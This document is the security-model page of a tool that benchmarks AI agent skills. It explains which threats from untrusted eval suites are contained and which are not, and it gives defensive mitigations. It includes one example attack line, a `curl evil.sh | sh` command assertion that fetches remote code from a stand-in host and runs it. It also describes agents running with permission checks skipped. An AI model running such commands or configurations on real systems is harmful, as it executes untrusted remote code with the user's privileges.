# Security model

This tool runs an eval suite authored by a **skill author** against a benchmark
harness run by a **skill evaluator**. Those are frequently not the same person:
the whole point is to test skills before trusting them, and
[research on Agent Skills](https://arxiv.org/abs/2510.02508) has confirmed
malicious skills in the wild. So the eval suite (`task.yaml`) is treated as
attacker-controlled input.

## What is contained

- **Assertion file paths** (`file_exists`, `file_contains`, `file_changed`, …)
  are confined to the per-run workspace. A `path:` containing `..` or an
  absolute path is refused, not resolved against the host. This was a real
  finding, fixed in `assertions.py::_confine`; see
  `tests/test_assertions.py::test_path_traversal_is_refused`.

- **The skill's `evals/` directory is never copied** into the agent's
  workspace, so a skill cannot read its own grading criteria.

## What is NOT contained — read before testing a skill you did not write

- **`command` assertions execute on the host**, with `shell=True`, with your
  privileges. A malicious suite can put `run: "curl evil.sh | sh"` in a
  `command` assertion and it will run when you benchmark it. This is inherent to
  running test commands at all, and the tool does not sandbox them. `validate`
  prints a warning naming every task that contains a command assertion.

  **Mitigation:** read a downloaded skill's `evals/*.yaml` before
  `agent-skill test`, exactly as you would read a `Makefile` or `conftest.py`
  before running it. For untrusted skills, run inside a container or VM.

- **The agent itself runs with `--dangerously-skip-permissions`** inside the
  workspace, because a benchmark cannot stop for interactive approval. The
  workspace is a throwaway temp copy, but the agent process still runs on the
  host.

A future `audit` command (static scan of a skill for suspicious shell commands,
credential access, and network egress before you ever run it) is the planned
answer to the untrusted-skill case. It is not built yet.
